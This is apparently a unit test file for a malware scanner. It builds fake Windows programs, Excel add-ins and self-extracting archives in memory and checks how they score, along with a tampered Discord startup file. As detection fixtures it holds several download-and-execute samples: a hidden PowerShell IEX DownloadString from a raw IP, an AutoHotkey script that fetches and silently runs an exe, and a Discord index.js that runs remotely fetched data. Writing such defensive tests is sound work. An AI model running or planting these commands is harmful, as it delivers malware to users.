# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Add-ins for Excel that are programs, and the start file of Discord (addins.py). The "add-ins" are made in memory, hold no code and are never
written to the disk; '~~' splits telling words."""
import lzma
import struct
import time
import unittest

from tests import _env  # noqa: F401
import addins as A
import engine as E

P = lambda s: s.replace('~~', '')
CORE = 'C:\\Users\\example\\AppData\\Local\\Discord\\app-1.0.9\\modules\\discord_desktop_core-1\\discord_desktop_core\\index.js'


def program(items):
    """A program with nothing but resources. items: [(type, name, contents)]"""
    va, head = 0x1000, 0x400
    kinds = sorted(dict.fromkeys(x[0] for x in items), key=lambda k: isinstance(k, int))
    size = 16 + 8 * len(kinds) + sum(16 + 8 * sum(x[0] == k for x in items) for k in kinds) + len(items) * (24 + 16)
    texts, tail = {}, b''
    for s in [k for k in kinds if isinstance(k, str)] + [x[1] for x in items]:
        texts[s] = size + len(tail)
        tail += struct.pack('<H', len(s)) + s.encode('utf-16-le')
    body = size + len(tail)
    top, second, third, leaves, data = b'', b'', b'', b'', b''
    at2 = 16 + 8 * len(kinds)
    at3 = at2 + sum(16 + 8 * sum(x[0] == k for x in items) for k in kinds)
    at4, n = at3 + 24 * len(items), 0
    top = struct.pack('<IIHHHH', 0, 0, 0, 0, sum(isinstance(k, str) for k in kinds), sum(isinstance(k, int) for k in kinds))
    for k in kinds:
        top += struct.pack('<II', k if isinstance(k, int) else 0x80000000 | texts[k], 0x80000000 | at2 + len(second))
        mine = [x for x in items if x[0] == k]
        second += struct.pack('<IIHHHH', 0, 0, 0, 0, len(mine), 0)
        for _, name, contents in mine:
            second += struct.pack('<II', 0x80000000 | texts[name], 0x80000000 | at3 + 24 * n)
            third += struct.pack('<IIHHHH', 0, 0, 0, 0, 0, 1) + struct.pack('<II', 1033, at4 + 16 * n)
            leaves += struct.pack('<IIII', va + body + len(data), len(contents), 0, 0)
            data += contents
            n += 1
    rsrc = top + second + third + leaves + tail + data
    rsrc = rsrc.ljust(-(-len(rsrc) // 512) * 512, b'\0')
    h = bytearray(head)
    h[:2] = b'MZ'
    struct.pack_into('<I', h, 0x3c, 0x80)
    h[0x80:0x84] = b'PE\0\0'
    struct.pack_into('<HHIIIHH', h, 0x84, 0x8664, 1, 0, 0, 0, 240, 0x2022)
    struct.pack_into('<H', h, 0x98, 0x20b)
    struct.pack_into('<II', h, 0x98 + 32, 0x1000, 0x200)
    struct.pack_into('<III', h, 0x98 + 56, va + len(rsrc), head, 0)
    struct.pack_into('<I', h, 0x98 + 108, 16)
    struct.pack_into('<II', h, 0x98 + 112 + 16, va, len(rsrc))
    h[0x188:0x190] = b'.rsrc\0\0\0'
    struct.pack_into('<IIII', h, 0x190, len(rsrc), va, len(rsrc), head)
    struct.pack_into('<I', h, 0x188 + 36, 0x40000040)
    return bytes(h) + rsrc


def rate(name, data, path=''):
    r = E.new_result(path or name)
    E.analyze_blob(r, name, data, E.new_ctx(), 0, **({'path': path} if path else {}))
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class AddIns(unittest.TestCase):
    def test_what_an_add_in_brings_along(self):
        inside = b'MZ' + b'library ' * 40
        data = program([('ASSEMBLY_LZMA', 'PAY', lzma.compress(inside, lzma.FORMAT_ALONE)), ('ASSEMBLY', 'PLAIN', inside), ('DNA', '__MAIN__', b'<DnaLibrary/>'), ('ICON', 'A', b'1234')])
        self.assertEqual(A.carried(data, E.resource_part(data)), [('PAY.dll', inside), ('PLAIN.dll', inside), ('__MAIN__.xml', b'<DnaLibrary/>')])

    def test_an_add_in_says_what_it_is(self):
        data = program([('DNA', '__MAIN__', b'<DnaLibrary/>')])
        self.assertIn(A.ADDIN, rate('prices.xll', data)[1])
        self.assertNotIn(A.ADDIN, rate('prices.dll', data)[1])

    def test_what_it_brings_along_counts(self):
        script = P('<DnaLibrary><![CDATA[ Shell("power~~shell -w hid~~den -c I~~EX (New-Object Net.Web~~Client).Down~~loadString(\'http://45.83.12.9/a\')") ]]></DnaLibrary>').encode()
        plain = rate('prices.xll', program([('SOURCE', 'A', b'public class A { }')]))[0]
        self.assertGreater(rate('prices.xll', program([('SOURCE_LZMA', 'A', lzma.compress(script, lzma.FORMAT_ALONE))]))[0], plain)

    def test_what_a_program_is_told(self):
        data = program([(10, 'RUNPROGRAM', b'setup.exe /q\0'), (10, 'POSTRUNPROGRAM', b'<None>\0'), (10, '>AUTOHOTKEY SCRIPT<', b'; <COMPILER: v1.1>\nMsgBox a'), ('ICON', 'A', b'1234')])
        self.assertEqual(A.told(data, E.resource_part(data)), (['setup.exe /q'], [b'; <COMPILER: v1.1>\nMsgBox a']))

    def test_the_command_of_a_setup(self):
        bad = P('power~~shell -w hid~~den -c I~~EX(New-Object Net.Web~~Client).Down~~loadString(\'http://45.83.12.9/a\')').encode()
        self.assertGreaterEqual(rate('a.exe', program([(10, 'RUNPROGRAM', bad + b'\0')]))[0], 45)
        for fine in (b'"dxwsetup.exe" /windowsupdate', b'cmd /c install.bat', P('power~~shell.exe -ExecutionPolicy Bypass -File install.ps1').encode()):
            self.assertNotIn('setup that runs', ' '.join(rate('a.exe', program([(10, 'RUNPROGRAM', fine + b'\0')]))[1]))

    def test_the_command_of_a_self_extracting_archive(self):
        stub, bad = program([('ICON', 'A', b'1234')]), P('power~~shell -w hid~~den -c I~~EX(New-Object Net.Web~~Client).Down~~loadString(\'http://45.83.12.9/a\')')
        seven = lambda s: stub + (';!@Install@!UTF-8!\r\nTitle="A"\r\n' + s + '\r\n;!@InstallEnd@!').encode() + b'7z\xbc\xaf\x27\x1c' + b'\0' * 90
        winrar = lambda s: stub + b'Rar!\x1a\x07\x01\0' + b'\1\2CMT' + ('Path=%temp%\r\nSilent=1\r\nSetup=' + s + '\r\n').encode() + b'\0' * 90
        end = len(stub)
        self.assertEqual(A.after_unpacking(seven('RunProgram="hidcon:nowait:a.exe \\"b c\\""'), end), ['a.exe "b c"'])
        self.assertEqual(A.after_unpacking(seven('ExecuteFile="a.exe"\r\nExecuteParameters="/s"'), end), ['a.exe /s'])
        self.assertEqual(A.after_unpacking(winrar('setup.exe /s'), end), ['setup.exe /s'])
        self.assertEqual(A.after_unpacking(stub + b'Setup=a.exe', end), [])
        for data in (seven('RunProgram="hidcon:' + bad + '"'), winrar(bad)):
            self.assertIn('setup that runs a harmful command', ' '.join(rate('a.exe', data)[1]))
        for data in (seven('RunProgram="setup.exe"'), winrar('cmd /c install.bat')):
            self.assertNotIn('setup that runs', ' '.join(rate('a.exe', data)[1]))

    def test_the_script_of_a_program(self):
        bad = P('#NoTrayIcon\nUrlDown~~loadToFile, http://45.83.12.9/a.exe, %A_Temp%\\a.exe\nR~~un, %A_Temp%\\a.exe,, Hide\n').encode()
        fine = rate('a.exe', program([(10, '>AUTOHOTKEY SCRIPT<', b'#Persistent\n^!n::Run, notepad.exe\nreturn\n')]))[0]
        self.assertGreaterEqual(rate('a.exe', program([(10, '>AUTOHOTKEY SCRIPT<', bad)]))[0], max(45, fine + 20))

    def test_what_lies_behind_the_program_changes_nothing(self):
        bad = P('#NoTrayIcon\nUrlDown~~loadToFile, http://45.83.12.9/a.exe, %A_Temp%\\a.exe\nR~~un, %A_Temp%\\a.exe,, Hide\n').encode()
        for name in ('>AUTOHOTKEY SCRIPT<', 'A'):
            data = program([(10, name, b'; <COMPILER: v1.1>\n' + bad)])
            alone = rate('a.exe', data)[0]
            self.assertGreaterEqual(alone, 45)
            for more in (b'\0' * 16, b'x' * 700):
                self.assertGreaterEqual(rate('a.exe', data + more)[0], 45, (name, len(more)))

    def test_lists_that_lead_back_to_themselves(self):
        data = bytearray(program([(10, 'A', b'x' * 20000)]))
        lo, hi = E.resource_part(bytes(data))
        data[lo:lo + 16] = struct.pack('<IIHHHH', 0, 0, 0, 0, 0, 2000)
        for k in range(2000):
            struct.pack_into('<II', data, lo + 16 + 8 * k, 10, 0x80000000)
        start = time.perf_counter()
        A.resources(bytes(data), (lo, hi))
        for text in (b'/*' * 60000, b'\n' * 60000 + b'x', b'/*x' * 40000):
            A.start_of_discord(CORE, text)
        self.assertLess(time.perf_counter() - start, 5)
        self.assertTrue(A.start_of_discord(CORE, b"require('./core.asar/*'); other();"))

    def test_what_could_not_be_opened_is_said(self):
        r = E.new_result('a.xll')
        r['name'] = 'a.xll'
        E.office_addin(r, program([('ASSEMBLY_LZMA', 'PAY', b'no such packing')]), E.new_ctx(), 0)
        self.assertTrue(r['incomplete'])

    def test_damaged_ones(self):
        data = program([('ASSEMBLY_LZMA', 'PAY', b'no such packing')])
        self.assertEqual(A.carried(data, E.resource_part(data)), [])
        for k in range(0x400, 0x500, 3):
            bad = data[:k] + b'\xff\xff\xff\xff' + data[k + 4:]
            A.carried(bad, E.resource_part(bad))

    def test_the_start_file_of_discord(self):
        own = b"module.exports = require('./core.asar');\n"
        for fine in (own, b"'use strict';\n// Discord\n" + own, b'require("C:\\\\Users\\\\example\\\\AppData\\\\Roaming\\\\BetterDiscord\\\\data\\\\betterdiscord.asar");\n' + own, b''):
            self.assertLess(rate('index.js', fine, CORE)[0], 20)
        changed = b"const h = require('https');\nh.get('https://a.example.invalid/x', q => q.on('data', d => run(d)));\n" + own
        self.assertGreaterEqual(rate('index.js', changed, CORE)[0], 45)
        self.assertNotIn(A.DISCORD, rate('index.js', changed, 'C:\\work\\app\\index.js')[1])


if __name__ == '__main__':
    unittest.main()
